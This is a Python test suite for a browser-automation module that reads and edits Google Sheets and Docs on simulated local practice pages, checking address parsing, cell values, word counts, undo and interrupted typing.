"""Google Sheets and Google Docs in the browser: gdocs.py. Practice pages that paint their cells and words the way Google's do; nothing is written to a real file.

    python lab/gdocs_test.py words                     which addresses, values and orders it takes. No window
    python lab/aside.py lab/gdocs_test.py              everything on practice pages, also through the planner with a scripted brain. No model
    python lab/aside.py lab/gdocs_test.py live         reads two files that Google shows to everybody, and writes nothing
"""
from here import LAB, ROOT, SCRATCH
import http.server, json, os, sys, threading, time, urllib.request
from contextlib import contextmanager, nullcontext
from html import escape
from pathlib import Path
from types import SimpleNamespace as Fake
from unittest.mock import patch
sys.path[:0] = [ROOT, LAB]; sys.stdout.reconfigure(encoding="utf-8")
import across, gdocs, page, pc, reader, undo
from pilot import Halt
from office import letters
good = []; WHAT = sys.argv[1] if len(sys.argv) > 1 else ""


def check(name, ok, seen=""):
    good.append(bool(ok)); print("PASS" if ok else "FAIL", name, "" if ok else f"| {seen!r}"[:900], flush=True)
def refuses(says, f):
    try: f()
    except (pc.Trouble, undo.Gone, undo.Left) as e: return says in str(e) or print("   it said:", e)
    print("   it did not refuse")
def timed(f): t = time.perf_counter(); out = f(); return out, round(1000 * (time.perf_counter() - t))
def cells(rows, r=1, c=0): return {f"{letters(c + x)}{r + y}": str(v) for y, row in enumerate(rows) for x, v in enumerate(row) if v != ""}


# ---- the files --------------------------------------------------------------
BUDGET = [["Item", "Amount"], ["Rent for the studio", "900"], ["Food", "$420.50"], ["Travel", "77"]]
BIG = [[f"r{r}c{c}" if (r + c) % 7 else "" for c in range(10)] for r in range(1, 1501)]
SHEETS = {"budget": {1: dict(title="Budget", tab="March", raw=cells(BUDGET), high=60, wide=8, at=[4, 1], delay=300), 2: dict(title="Budget", tab="April", raw=cells([["Other sheet"]]), high=60, wide=8)},
          "odd": {5: dict(title="Odd", tab="Odd", raw={**cells([["Title over three", "", "", "end"], ["one\ntwo\n\nthree", "b2", "", "d2"], ["3", "3", "3", "3"], ["", "", "", "4"], ["left", "c", "", "7"], ["", "6", "", "6"]]), "B8": "2\n3\n9", "D8": "x"}, high=9, wide=4, merged=[[1, 0, 1, 3], [5, 0, 2, 1]], frozen=1)},
          "big": {7: dict(title="Big", tab="Big", raw=cells(BIG), high=1500, wide=10)},
          "view": {1: dict(title="View", tab="View", raw=cells(BUDGET), high=60, wide=8, view=1)}, "deaf": {1: dict(title="Deaf", tab="Deaf", raw=cells(BUDGET), high=60, wide=8, deaf=1)},
          "shut": {1: dict(title="Shut", tab="Shut", raw=cells(BUDGET), high=60, wide=8, nocopy=1)}, "locked": {1: dict(title="Locked", tab="Locked", raw=cells(BUDGET), high=60, wide=8, locked="B7")}}
LINES = ["Meeting notes", "We met on Monday.", "The deposit is 3,150 dollars."] + [f"Point {i} of the long part, which nobody can see without scrolling." for i in range(120)] + ["The very last sentence names Zanzibar."]
DOCS = {"notes": dict(title="Notes", lines=LINES, delay=1200), "read": dict(title="Read", lines=LINES, view=1), "mute": dict(title="Mute", lines=LINES, deaf=1), "away": dict(title="Away", lines=["One line."], away=1), "blank": dict(title="Blank", lines=[""])}


def copy_of(s, gid):
    """What Google's plain copy looks like, as far as Windows is told of it."""
    show, gone, span = s.get("shown") or {k: v.lstrip("'") for k, v in s["raw"].items()}, set(), {}
    for r, c, h, w in s.get("merged", []): span[r, c] = f' rowspan="{h}" colspan="{w}"'; gone |= {(y, x) for y in range(r, r + h) for x in range(c, c + w)} - {(r, c)}
    out = ["<tr><th></th>" + "".join(f'<th id="{gid}C{c}">{letters(c)}</th>' for c in range(s["wide"])) + "</tr>"]
    for r in range(1, s["high"] + 1):
        out.append(f'<tr><th id="{gid}R{r - 1}"><div>{r}</div></th>' + "".join(f'<td{span.get((r, c), "")}>{escape(show.get(f"{letters(c)}{r}", "")).replace(chr(10), "<br>")}</td>' for c in range(s["wide"]) if (r, c) not in gone) + "</tr>")
        if r == s.get("frozen"): out.append('<tr><th style="height:3px"></th>' + "<td></td>" * s["wide"] + "</tr>")
    return f'<title>{s["title"]} - Google Drive</title><table border=1>{"".join(out)}</table>'


class Pages(http.server.BaseHTTPRequestHandler):
    def log_message(self, *_): pass
    def handle(self):
        try: super().handle()
        except ConnectionError: pass            # the browser was closed
    def give(self, text, kind="text/html"):
        self.send_response(200); self.send_header("Content-Type", kind + "; charset=utf-8"); self.end_headers(); self.wfile.write(text.encode())
    def do_GET(self):
        path, _, q = self.path.partition("?"); part = path.split("/"); q = dict(x.split("=") for x in q.split("&") if "=" in x)
        if path == "/state":
            if q["id"] in DOCS: return self.give(json.dumps(DOCS[q["id"]]), "application/json")
            file = SHEETS[q["id"]]; gid = int(q["gid"]) if q["gid"].isdigit() else next(iter(file))
            return self.give(json.dumps(dict(file[gid], gid=gid, tabs=[[g, s["tab"]] for g, s in file.items()])), "application/json")
        if part[-1] == "htmlview":          # it begins with the first sheet, and goes to the one after the # by itself
            file = SHEETS[part[3]]
            if any(s.get("nocopy") for s in file.values()): return self.give("<title>Sorry</title><p>You cannot do that with this file.")
            return self.give("<body><script>const all=" + json.dumps({g: copy_of(s, g) for g, s in file.items()}).replace("</", "<\\/") + ";const go=()=>document.body.innerHTML=all[(/gid=(\\d+)/.exec(location.hash)||[])[1]]||Object.values(all)[0];document.body.innerHTML=Object.values(all)[0];setTimeout(go,150)</script>")
        if part[-1] == "mobilebasic": d = DOCS[part[3]]; return self.give(f"<title>{d['title']}</title><h1>{d['title']}</h1>" + "".join(f"<p>{escape(x) or '<br>'}</p>" for x in d["lines"]))
        if path == "/orders": return self.give("<title>Orders</title><h1>Orders</h1><table border=1><tr><th>Order<th>Total</tr>" + "".join(f"<tr><td>{o}<td>{t}</tr>" for o, t in ORDERS) + "</table>")
        if path == "/chat": return self.give("<title>Chat</title><h1>Chat</h1><p>A page where every letter does something.</p><textarea autofocus></textarea><script>window.S={keys:0};addEventListener('keydown',()=>S.keys++,true);addEventListener('input',()=>S.keys++,true)</script>")
        self.give((Path(__file__).parent / "gdocs.html").read_text("utf-8")) if part[-1] == "edit" else self.send_error(404)
    def do_POST(self):
        d = json.loads(self.rfile.read(int(self.headers["Content-Length"]))); self.give("{}", "application/json")
        DOCS[d["id"]].update(lines=d["lines"]) if d["id"] in DOCS else SHEETS[d["id"]][int(d["gid"])].update(raw=d["raw"], shown=d["shown"])


ORDERS = [(f"TP-{40817 + i * 37}", f"${19.5 + i * 7.35:.2f}") for i in range(24)]


def document_copies():
    """The URL of the plain copy, and where the browser came back to, without opening a window."""
    base = gdocs.HOST + "/document/d/test"
    edit, copy = base + "/edit?tab=t.1", base + "/mobilebasic"
    w = Fake(url=edit, tap=True, at=dict(window_id=1), glimpse=lambda: 1)
    w.read = w.steady = lambda: w
    g = gdocs.Gdocs(Fake(private=lambda: None))
    seen = []

    def aside(window, url, got, wait):
        check("asked for the selected tab", url == copy + "?tab=t.1", url)
        side = Fake(url=copy + "?tab=t.0", loading=lambda: True, doc="Title\nOther tab")
        check("the previous address while loading is not read", got(side) is None)
        side.url, side.loading, side.doc = returned, lambda: False, "Title\nSaved text"
        first = got(side)
        return first or got(side)

    g.aside = aside
    find = lambda: g.serve(dict(do="gdoc", find="Saved"), w)
    with patch.object(gdocs.gecko, "raised", lambda *_: nullcontext()), patch.object(gdocs, "whole", lambda doc: seen.append(doc) or doc):
        returned = copy + "?usp=sharing&tab=t.1#heading=abc"
        check("the requested tab loads and can be reused", "1 match" in find() and g.whole(w, still=True).text == "Saved text")
        for returned in (copy + "?tab=t.0", copy, copy + "?tab=t.1&tab=t.0", copy.replace("/test/", "/other/") + "?tab=t.1"):
            seen.clear()
            check(f"a different or uncertain copy is never read or kept: {returned}", refuses("document tab", find) and not seen and g.whole(w, still=True) is None, seen)
        returned = copy + "?tab=t.1"
        w.steady = lambda: setattr(w, "url", base + "/edit?tab=t.0")
        check("a change in the original tab during the read invalidates the result", refuses("tab changed", find) and not g.kept)


def interrupted():
    """A key can wait twice for a modifier. Only completed sends belong to the interrupted cell."""
    cell = (2, 0)
    for value, prefix in (("First line", "Fi"), ("First line\nSecond line", "First"), ("First line\nSecond line", "First line"),
                          ("First line\nSecond line", "First line\n"), ("First line\n\nSecond line", "First line\n\nSec"),
                          ('=IF(A1,\n"Monday", "Friday")', '=IF(A1,\n"Mon')):
        g = gdocs.Gdocs(Fake(terppilot=Fake(halted=False)))
        w = Fake(at={"window_id": 1}, body=[], text="", away=False, keys=[], quit=lambda: False)
        w.url = gdocs.HOST + "/spreadsheets/d/book/edit#gid=1"
        w.read = lambda: Fake(url="about:blank") if w.away else w
        at = Fake(GetCurrentPropertyValue=lambda _: w.text, CurrentHasKeyboardFocus=True)
        on = dict(cells=at, bar=dict(el=Fake(CurrentClassName="")))

        def stay(*_):
            if w.away:
                raise pc.Trouble("another tab")

        def send(text, sure, ready, *, delivered):
            for char in text:
                ready()
                ready()
                w.keys.append(char)
                w.text += char
                w.away = w.text == prefix
                delivered()

        def chord(keys, stay=None):
            if stay: stay()
            assert keys == "alt+enter"
            w.keys.append(keys)
            w.text += "\n"
            w.away = w.text == prefix

        w.chars, w.chord, g.stay = send, chord, stay
        g.tour = lambda window, cells, do, *args, **kw: {c: do(on, c) for c in cells}
        key, was, kept = g.fits(w), {cell: "=A1+1" if value.startswith("=") else "Original"}, {}
        g.shows = lambda *_: was[cell]
        ok = refuses("another tab", lambda: g.write(w, {cell: value}, was, kept))
        check(f"the last completed letter or line break: {prefix!r}", ok and w.text == prefix and isinstance(kept.get(cell), undo.Begun) and kept[cell] == prefix, kept)
        count = len(w.keys)
        back = lambda: g.unput(w, key, was, kept, {})
        check("not on the other tab", refuses("not showing", back) and len(w.keys) == count)
        w.away = False
        on.update(before=was[cell], same=0, least=.01, calm=True)
        on["bar"]["el"].GetCurrentPropertyValue = lambda _: prefix.replace("\n", "\r\n") + "\r\n"
        check("remove only the formula bar's own line break", gdocs.Gdocs.shows(g, on, undo.Begun(prefix)) == prefix)
        for changed in (prefix[:-1], prefix + "!", prefix.swapcase(), prefix.replace("\n", " "), "'" + prefix):
            if changed == prefix: continue
            g.shows = lambda *_: changed
            check(f"leave his later edit {changed!r}", refuses("changed", back) and len(w.keys) == count)
        with patch.object(g, "shows", side_effect=[prefix, prefix.swapcase()]):
            check("an edit between the two reads also stays", refuses("in it now", back) and len(w.keys) == count)
        g.shows = lambda *_: prefix
        with patch.object(g, "write", return_value=was) as restore:
            check("put back the old cell", back() == [] and restore.call_args.args[1] == was)


def stopped_in_cell():
    """Use Page.chars with a fake message queue. A stop at a piece boundary is not an old stop."""
    cell = (1, 0)
    for cut, signal in (("Fi", page.Stop), ("First", page.Stop), ("First\n", page.Stop), ("Fi", Halt)):
        g = gdocs.Gdocs(Fake(terppilot=Fake(halted=False)))
        w = Fake(at={"window_id": 1}, body=[], fox=False, stir=lambda: None, hears=lambda: True, was_stop=None, text="", stopped=False)
        w.quit = lambda: w.stopped
        w.had_stop = lambda: page.Page.had_stop(w)
        w.chars = lambda *args, **kw: page.Page.chars(w, *args, **kw)
        at = Fake(GetCurrentPropertyValue=lambda _: w.text, CurrentHasKeyboardFocus=True)
        on = dict(cells=at, bar=dict(el=Fake(CurrentClassName="")))
        g.tour = lambda window, cells, do, *_: do(on, cell)
        g.stay = lambda *_: None
        g.shows = lambda *_: "Original"
        sent, kept = [], {}

        @contextmanager
        def held(minds, stay):
            stay(); stay()       # a modifier went down during the first check
            yield

        def push(key):
            sent.append(key)
            w.text += key
            if w.text == cut:
                if signal is Halt: g.host.terppilot.halted = True
                else: w.stopped = True
            return 1

        def chord(key, stay):
            stay()
            push("\n" if key == "alt+enter" else key)

        w.held, w.chord = held, chord
        messages = Fake(SendMessageTimeoutW=lambda hwnd, msg, unit, *_: push(chr(unit)))
        stopped = False
        with patch.object(page, "u", messages), patch.object(page, "native", Fake(HANDS=range(5), FED={})):
            try: g.write(w, {cell: "First\nSecond"}, {cell: "Original"}, kept)
            except signal: stopped = True
        check(f"{signal.__name__} after {cut!r}: only escape follows", stopped and sent == [*cut, "escape"] and not kept, (sent, kept))


def plain_words():
    interrupted()
    stopped_in_cell()
    document_copies()
    at = "https://docs.google.com/"
    for url, want in ((at + "spreadsheets/d/AB-c_1/edit?gid=12#gid=34", ("spreadsheets", "34")), (at + "spreadsheets/u/1/d/AB/edit", ("spreadsheets", "")), (at + "document/d/AB/edit?tab=t.0", ("document", "t.0")), (at + "document/u/0/d/AB/view", ("document", "")),
                      (at + "a/firm.example/spreadsheets/d/AB/edit#gid=0", ("spreadsheets", "0")), (at + "spreadsheets/d/e/2PACX/pubhtml", None), (at + "document/u/0/", None), (at + "presentation/d/AB/edit", None), ("https://docs.google.com.evil.example/document/d/AB/edit", None), ("", None)):
        key = gdocs.Gdocs.key(url); check(f"address {url[8:60]}", (key and key[1:]) == want, key)
    for want, got, ok in (('=COUNTIF(A2:A9,"A B")', '=COUNTIF(A2:A9,"AB")', 0), ('="A  B"', '="A B"', 0), ('="A"', '="a"', 0), ('=if(A1, "a""b", "")', '=IF(A1,"a""b","")', 1),
                          ("1200", "1,200.00", 1), ("0012", "'0012", 1), ("0012", "12", 0), ("=sum(A1:A3)", "=SUM(A1:A3)", 1), ("=A1+1", "=A1+2", 0), ("2026-03-01", "3/1/2026", 1), ("2026-03-01", "3/2/2026", 0), ("Dec 24", "12/24/2026", 1), ("5/6/85", "5/6/1985", 1), ("5/6/26", "5/6/2026", 1), ("5/6/85", "5/6/1986", 0), ("9:30", "9:30:00 AM", 1), ("3-4", "3/4/2026", 0),
                          ("45%", "45.00%", 1), ("0.45", "45%", 0), ("", "", 1), ("", "x", 0), ("x", "", 0), ("two\nlines", "two\nlines", 1), ("true", "TRUE", 1), ("8,5", "85", 0), ("8,5", "8,50", 1), ("1.200,50", "1200,5", 1), ("1,200", "1200", 1), ("€5", "$5.00", 0), ("5", "$5.00", 1), ("1,2,3", "123", 0), ("Rent", "Rent for the studio", 0)):
        check(f"{want!r} put in, {got!r} in the bar: {'the same' if ok else 'not the same'}", gdocs.held(want, got) == bool(ok))
    check("numbers that a sheet would change get the mark in front", [gdocs.raw(x) for x in ("0012", "+1 555 0100", "12345678901234567", "@ada", "0.5", "0", "12", "+50")] == ["'0012", "'+1 555 0100", "'12345678901234567", "'@ada", "0.5", "0", "12", "+50"])
    for said, want in (("Put 45 in C7", ("45", "C7")), ("Please enter $1,200.50 into cell AB12, please.", ("$1,200.50", "AB12")), ("Can you put -5.5% in b 3?", ("-5.5%", "b 3")), ("put rent in C7", None), ("put 45 in the box", None), ("type 5 in A1 and send it", None)):
        m = gdocs.PUT.fullmatch(said); check(f"{said} -> {want}", (m and (m["v"], m["at"])) == want, m)
    g = gdocs.Gdocs(Fake()); wrote = {}
    g.fits, g.walk, g.write = lambda w: True, lambda w, at: dict.fromkeys(at, "kept"), lambda w, want, *a: wrote.update(want) or want
    check("two values down instead of across stay out of the next row", refuses("A2:B2", lambda: g.gsheet_put(Fake(at=dict(window_id=1)), dict(put=[[5], [9]], at="A2:B2"))) and not wrote, wrote)
    calls = []
    g = gdocs.Gdocs(Fake(private=lambda: calls.append("private"))); w = Fake(url=gdocs.HOST + "/document/d/test/edit", tap=True); w.read = lambda: w
    g.whole = lambda *a: calls.append("fetch") or gdocs.Paper("Title\nOne two three.")
    for action, value, part in (("read", 1, "One two"), ("count", "words", "3 words"), ("find", "two", "1 match")):
        calls.clear()
        step = dict(do="gdoc", **{action: value})
        got = g.serve(step, w)
        check(f"{action} marks private before reading and keeps the result out of the step log", calls == ["private", "fetch"] and part in got and g.told(step) == "Read it", (calls, got, g.told(step)))
    g.whole = lambda *a: gdocs.Paper("Fee\nFees went up. Fee, fee!\n" + "More. " * 1000 + "Ada’s fee: $3.50.")
    find = lambda s: g.serve(dict(do="gdoc", find=s), w)
    got = find("fee"); check("only whole words, also twice on one line, without the title", "3 matches" in got and "Fee, fee!" in got and "$3.50" in got, got[:200])
    got = find("Ada's fee: $3.50"); check("the very words, even past the first part of one paragraph", "1 match" in got and "$3.50" in got and len(got) < 500, got[:200])
    check("not a pattern, not a blank and not an edit", "0 matches" in find("F.e") and refuses("words", lambda: find(" ")) and refuses("", lambda: g.serve(dict(do="gdoc", find="fee", add="rent"), w)))
    got = find("More"); check("all the matches counted, only the first few shown", "1000 matches" in got and "first" in got and len(got) <= gdocs.PIECE)
    g.whole = lambda *a: gdocs.Paper("Title\nFee: 1,200.50. Other fee: 1.200,50.")
    check("neither end of a number is a whole match", all("0 matches" in find(x) for x in ("1,200", "1.200", "200.50", "50", "Fee: 1,200")))
    check("punctuation around words and complete amounts still matches", "2 matches" in find("fee") and all("1 match" in find(x) for x in ("1,200.50", "1.200,50")))
    g.whole = lambda *a: gdocs.Paper("Title\n明日は東京に行きます。料金Feeは1,200.50円。Fees")
    check("Tokyo and a Latin word beside Japanese need no spaces", "1 match" in find("東京") and "1 match" in find("fee") and "0 matches" in find("ee"))
    check("the complete price beside Japanese, not part of it", "1 match" in find("1,200.50") and "0 matches" in find("1,200"))
    g.whole = lambda *a: gdocs.Paper("Title\n私は学生です。明日学校に行きます。")
    count = lambda: g.serve(dict(do="gdoc", count="words"), w)
    if sys.platform == "win32":
        got = count()
        check("Japanese words, not spaces or individual characters", "counted 9 words" in got, got)
        check("mixed writing keeps hyphens, quotes and prices together", gdocs.word_count("One-word Ada’s 1,200.50円。東京") == 5)
    with patch.object(gdocs.c, "CDLL", side_effect=OSError):
        check("without the word dictionaries no count is guessed", refuses("word count", count))
        check("counting spaced words still works", gdocs.word_count("One-word Ada’s 1,200.50 —") == 3)
    g.whole = lambda *a: gdocs.Paper("Title\n" + "a" * gdocs.PIECE + "last word\nNext paragraph.")
    read = lambda n: g.serve(dict(do="gdoc", read=n), w)
    check("a long paragraph goes on in the next part", read(1) == "a" * gdocs.PIECE + "\n(part 1 of 2)" and read(2) == "last word\nNext paragraph.\n(part 2 of 2)")
    # the list in a sheet, and which open sheet he means
    def sheet(rows): s = object.__new__(gdocs.Sheet); s.cells = {(r, c): dict(text=x) for r, row in enumerate(rows, 1) for c, x in enumerate(row) if x}; s.wide, s.high = max(map(len, rows), default=0), len(rows) + 1; return s
    two = [["Stock"], [], ["Item", "Count"], ["Mugs", "4"], [], ["Jugs", ""], [], [], ["Name", "Phone"], ["Ada", "12"]]
    check("a title is not the heading, one empty row does not end a list, two do", [r for r, _ in sheet(two).block()] == [3, 4, 6] and sheet(two).block()[0][1] == ["Item", "Count"], sheet(two).block()); check("his cell says which of two lists", [r for r, _ in sheet(two).block(10)] == [9, 10], sheet(two).block(10))
    split = [["Name", "Mail"], ["Ada", "a@x"], [], ["Bo", "b@x"], [], [], ["Cy", "c@x"], ["Di", "d@x"]]; s = sheet(split); got = [r for r, _ in s.block()], s.beyond; check("rows below two empty ones are not dropped without a word", got[0] == [1, 2, 4] and "2 more rows, from row 7 on" in got[1], got)
    s = sheet(two); s.block(10); far = s.beyond; s.block(); check("a list above counts as well, a title does not", "3 more rows, from row 3 on" in far and "2 more rows, from row 9 on" in s.beyond, (far, s.beyond)); s = sheet(split[:4]); s.block(); check("and nothing is said where nothing is left", s.beyond == "", s.beyond)
    check("no list at all, and only a heading", sheet([]).block() == [] == sheet([["Item", "Count"]]).block() == sheet([["1", "2"], ["3", "4"]]).block())
    label = lambda x: gdocs.TITLE.sub("", x); check("what the tab of a sheet is called in six languages", [label(x) for x in ("Team - Google Sheets", "Team - Google Tabellen", "Team - Hojas de cálculo de Google", "Team - Google Sheets - Google Sheets", "Team - Planilhas Google", "Team - Fogli Google")] == ["Team", "Team", "Team", "Team - Google Sheets", "Team", "Team"] and not gdocs.TITLE.search("How to use Google Sheets well"))
    was = page.tabs, gdocs.gaming.closed; page.tabs = lambda h: {1: [dict(id=1, label="Team - Google Sheets"), dict(id=2, label="News")], 2: [dict(id=3, label="Team rota - Google Sheets")], 3: [dict(id=4, label="Salaries - Google Sheets")]}[h]; gdocs.gaming.closed = lambda h: h == 3 and "private"
    try:
        g = gdocs.Gdocs(Fake(desktop=Fake(windows=lambda: [dict(window_id=i, app_name="chrome.exe") for i in (1, 2, 3)]), terppilot=None)); read = []; g.read_tab = lambda x, id: read.append(id) or Fake(all=lambda: sheet(two))
        check("a private window is not named", [t for *_, t in g.opened()] == ["Team", "Team rota"], g.opened()); g.rows("Team"); g.rows("rota"); check("the whole name before a part of it", read == [1, 3], read); check("which one is asked, not guessed", refuses("Ask him which one", lambda: g.rows("")) and refuses("no Google sheet of that name", lambda: g.rows("Salaries")) and read == [1, 3])
    finally: page.tabs, gdocs.gaming.closed = was


class Script:
    """A brain that writes what the test tells it to, and keeps what it was asked."""
    short, slow, cut, long, name = True, False, 0, 10 ** 9, "script"
    def __init__(self): self.asked, self.next = [], []
    def ask(self, prompt, on_text=None, picture=None): self.asked.append(prompt); step = self.next.pop(0); on_text((step(prompt) if callable(step) else step) + "\n")
    def drop(self): return True


class Room:
    """One Chrome window of its own, with the real planner, reader and undo around it."""
    def __init__(self, url):
        import lab_chrome as lc
        from hands import Hands; from desktop import Desktop; from pilot import TerpPilot
        self.lc, self.h = lc, Hands("gdocs"); self.h.call("set_agent_cursor_enabled", enabled=False)
        self.p, self.hwnd = lc.start(self.h, url); self.d = Desktop(self.h, only={self.p.pid}); self.d.watching = False
        self.brain, self.asked, self.yes = Script(), [], False
        self.L = L = TerpPilot(self.h, self.brain, lambda what, chosen="": (self.asked.append((what, chosen)), self.yes() if callable(self.yes) else self.yes)[1], lambda k, **f: k in ("repair", "note") and print("      ", k, str(f)[:300]))
        L.services = dict(pc=lambda s, w: None); self.host = H = Fake(terppilot=L, desktop=self.d, hands=self.h, approve=lambda what, chosen="": L.approve(what, chosen), system=Fake(selected=lambda w: ""), brain=lambda kind: Fake(real=None, warm=lambda: None), addons={})
        H.private = lambda: None; H.gdocs, H.across = self.g, _ = gdocs.Gdocs(H), across.Across(H); H.reader = reader.Reader(H); H.reader.shut.set(); H.addons.update(gdocs=H.gdocs, across=H.across, reader=H.reader)
        H.owner = lambda do: next((a for a in H.addons.values() if do in a.DO), None); H.quick = lambda t, w: H.gdocs.quick(t, w); L.host = H
    def tab(self, url): urllib.request.urlopen(urllib.request.Request(f"http://127.0.0.1:{self.lc.PORT}/json/new?{url}", method="PUT"), timeout=5).read(); time.sleep(.8)
    def go(self, path):
        self.js(f"location.href = {BASE + path!r}; 1"); time.sleep(.5); undo.until(lambda: self.js("document.readyState == 'complete' && !!(typeof S != 'undefined' && S.keys >= 0 || document.querySelector('table'))") and path in self.at().url, 6); time.sleep(.3); self.L.halted = False; return self.at()
    def at(self): self.d.windows(); self.d.front = self.hwnd; return self.d.current().read()
    def js(self, code, title=None):
        """What the page in the first tab says about itself."""
        found = self.lc.pages(); t = self.lc.Tab(next(x for x in found if title is None and x["url"].startswith(BASE) and "/d/" in x["url"] or title and title in x["title"])["webSocketDebuggerUrl"])
        try: return t.js(code)
        finally: t.close()
    def raw(self): return {k: v for k, v in json.loads(self.js("JSON.stringify(S.raw)")).items() if v}
    def tabs(self): return [t["label"].split(" - ")[0] + "*" * bool(t["selected"]) for t in page.tabs(self.hwnd)]
    def step(self, **step): self.asked.clear(); self.L.halted = False; self.L.past.begin(); return self.g.serve(step, self.at())
    def undo(self): self.say("undo that"); return self.L.past.report or (False, "")
    def say(self, goal, *answers): self.brain.next, self.brain.asked = list(answers), []; self.asked.clear(); return self.L.run(goal, self.at(), 8, self.d, ())
    def close(self): self.d.watching = False; self.lc.stop(); self.h.close()


def exact(t, rows):
    """Every cell, nothing more and nothing less."""
    return {f"{letters(c)}{r}": x["text"] for (r, c), x in t.cells.items() if r and x["text"]} == {k: across.flat(v) for k, v in rows.items() if v}


def reading(R):
    g = R.g; w = R.at(); at = lambda: (R.js("S.cell()"), R.tabs())
    before = at(); t, ms = timed(lambda: g.whole(w)); check(f"a sheet is read exactly, with the row and column names it has itself ({ms} ms)", exact(t, SHEETS["budget"][1]["raw"]) and t.high == 61, t.paper()[:6])
    check("his tab, his cell and his sheet are as they were, and there is no other tab", at() == before and before[0] == "B4" and len(before[1]) == 2, (before, at()))
    check("the same picture again: nothing is opened a second time", timed(lambda: g.whole(R.at()))[1] < 400)
    seen = g.seen(R.at()); check("the planner is told which sheet it is, what he is at, and the steps", '"March"' in seen and '["April"]' in seen and 'in B4, which has "77"' in seen and '"put"' in seen, seen)
    got = R.host.reader.read(R.at()); check("a question gets all of it, and what was left out is said", "2 | Rent for the studio | 900" in got.text and "B4" in got.near and "April" in got.gaps[0], (got.text, got.near, got.gaps))
    check("a few cells are read where they stand", R.step(do="gsheet", read="A2:B3") == "A2: Rent for the studio\nB2: 900\nA3: Food\nB3: $420.50" and at() == before, at())
    w = R.go("/spreadsheets/d/budget/edit?gid=2#gid=2"); t = g.whole(w); check("the second sheet of a file is not taken for the first", t.text(1, 0) == "Other sheet" and len(t.paper()) == 2, t.paper()[:3])
    w = R.go("/spreadsheets/d/odd/edit?gid=5#gid=5"); t = g.whole(w); check("merged cells, several lines in a cell and a row that stays in view do not shift anything", exact(t, SHEETS["odd"][5]["raw"]), t.paper())
    w = R.go("/spreadsheets/d/big/edit?gid=7#gid=7"); t, ms = timed(lambda: g.whole(w)); check(f"1,500 rows, all 15,000 cells ({ms} ms)", exact(t, SHEETS["big"][7]["raw"]), t.paper()[:3])
    text = R.step(do="gsheet", read="all"); check("a long one says how to go on", len(text) < 6000 and 'read "A' in text[-90:] and f"\n{text.split(chr(34) + 'A')[-1].split(':')[0]} | " not in text, text[-200:])
    R.L.halted = False; more = R.host.across.more(w, still=True); check("while he may still be talking, no tab is opened", isinstance(g.whole(w, still=True), gdocs.Sheet) and (g.kept.clear(), "not read yet" in R.host.across.more(w, still=True))[1], more[:200])
    g.kept.clear(); had = R.tabs(); threading.Thread(target=lambda: undo.until(lambda: len(page.tabs(R.hwnd)) > len(had), 5) and setattr(R.L, "halted", True), daemon=True).start()
    try: g.whole(R.at()); halted = False
    except Halt: halted = True
    check("stop while it reads: it ends, and the tab that was opened is closed again", halted and R.tabs() == had, (halted, R.tabs())); R.L.halted = False
    w = R.go("/spreadsheets/d/shut/edit?gid=1#gid=1"); check("a file without a plain copy: it says so, and his tab is back", refuses("does not give a plain copy", lambda: g.whole(w)) and len(R.tabs()) == 2 and R.tabs()[0] == "Shut*", R.tabs())
    w = R.go("/document/d/notes/edit?tab=t.0"); got = R.host.reader.read(w); check("a document: every line, also the last one", got.text.split("\n") == LINES and not got.gaps, got.text[:300])


def writing(R):
    cell, writes = (1, 1), []
    fake = Fake(here=lambda *_: None, walk=lambda *_: {cell: "abc"}, write=lambda *args: writes.append(args), kept={})
    try:
        gdocs.Gdocs.unput(fake, Fake(at={"window_id": 1}), "book", {cell:"before"}, {cell:undo.Begun("abcdef")}, {})
    except undo.Left:
        pass
    check("a shorter prefix in the cell now can be his own edit", not writes)
    g = R.g; new = [[f"Item {i}", i * 11 + .5] for i in range(24)]; R.go("/spreadsheets/d/budget/edit?gid=1#gid=1"); was = R.raw()
    said, ms = timed(lambda: R.step(do="gsheet", put=new, at="A6")); now = R.raw()
    check(f"24 rows of two cells: 48 of 48 are in, his cell is back ({ms} ms)", now == {**was, **cells(new, 6)} and said == "Filled in A6:B29." and not R.asked and R.js("S.cell()") == "B4", (said, now))
    out, ms = timed(R.undo); check(f"undo empties those 48 again and nothing else ({ms} ms)", out[0] and R.raw() == was, (out, R.raw()))
    said = R.step(do="gsheet", put=[["Rent", "0012"], ["Tra", "2026-03-01"], ["Total", "=SUM(B2:B4)"]], at="A5"); now = R.raw()
    check("a word is not finished from the cells above, 0012 stays, a date is one, and the sum is told", [now.get(k) for k in ("A5", "B5", "A6", "B6", "B7")] == ["Rent", "'0012", "Tra", "3/1/2026", "=SUM(B2:B4)"] and said == "B7 is now 1397.5.", (said, now))
    R.js("S.raw.A6 = 'his own'; 1"); out = R.undo(); check("undo leaves what he changed since", R.raw() == {**was, "A6": "his own"} and "1 cell you changed since stays" in out[1], (out, R.raw())); R.js("S.raw.A6 = ''; 1")
    check("a formula that does not work is not called done", refuses("in C2 gives #DIV/0!", lambda: R.step(do="gsheet", put="=B2/0", at="C2")), R.raw()); R.undo(); check("and it can be taken back", R.raw() == was, R.raw())
    check("what is there already is not typed again", R.step(do="gsheet", put=[["Food", "420.5"]], at="A3").endswith("already.") and R.raw() == was)
    apart = [(2, 0), (4, 0), (3, 1), (9, 0)]; seen = [g.walk(R.at(), apart) for _ in range(8)]; check("cells that are not beside each other: each one is read, and never the one beside the last", all(x == {(2, 0): "Rent for the studio", (4, 0): "Travel", (3, 1): "$420.50", (9, 0): ""} for x in seen), [x for x in seen if x != seen[0]] or seen[0])
    # the bar follows late, as on a slow PC, and nobody knows yet how late
    full = R.raw(); some = {f"{letters(c)}{r}": f"{letters(c)}{r}" for r, c in ((20, 0), (22, 1), (25, 2), (27, 0), (28, 2))}; block = [(r, c) for r in range(20, 29) for c in range(3)]
    for late in (4, 60, 300):
        R.js(f"S.late = {late}; Object.assign(S.raw, {json.dumps(some)}); 1"); wrong, took = {}, {}
        for name, which, want in (("apart", apart, {(2, 0): "Rent for the studio", (4, 0): "Travel", (3, 1): "$420.50", (9, 0): ""}), ("a block that is mostly empty", block, {at: some.get(f"{letters(at[1])}{at[0]}", "") for at in block}), ("nothing at all", [(r, c) for r, c in block if r in (23, 24)], None)):
            g.lags.clear(); time.sleep(.6); t = time.perf_counter(); got = g.walk(R.at(), which); took[name] = round(time.perf_counter() - t, 2); want = want or dict.fromkeys(which, "")
            if got != want: wrong[name] = {k: (v, want[k]) for k, v in got.items() if v != want[k]}
        check(f"the bar is {late} ms late: every cell has its own text", not wrong, wrong); print("      ", took)
